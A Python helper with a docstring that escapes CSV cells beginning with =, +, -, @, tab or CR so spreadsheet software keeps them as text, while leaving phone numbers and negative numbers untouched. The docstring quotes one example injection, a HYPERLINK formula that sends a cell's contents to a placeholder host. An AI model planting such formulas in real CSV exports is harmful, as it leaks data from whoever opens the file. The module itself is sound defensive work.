"""CSV cells that Excel would run as a formula (Row 72).

Excel treats a cell starting with = + - @ (or tab / CR) as a formula, so a
user agent or a name such as =HYPERLINK("http://x/?"&A2,"Open") turns into a
live link when the DPO opens the export. Such cells get a leading ' so they
stay text.

A cell starting with + or - that holds only digits, spaces and . - ( ) is left
alone: it cannot call a function or reference another cell, and phone numbers
(+84 912 345 678) and negative numbers keep their exact text.

The same rule is copied verbatim in every service that writes CSV; keep the
copies identical (script-test/row72-csv-formula checks this).
"""
import re
from typing import Any

_ALWAYS = ("=", "@", "\t", "\r")
_PLAIN_NUMBER = re.compile(r"[+-][0-9 ().\-]*")


def csv_cell(value: Any) -> Any:
    if not isinstance(value, str) or not value:
        return value
    if value.startswith(_ALWAYS) or (value[0] in "+-" and not _PLAIN_NUMBER.fullmatch(value)):
        return "'" + value
    return value
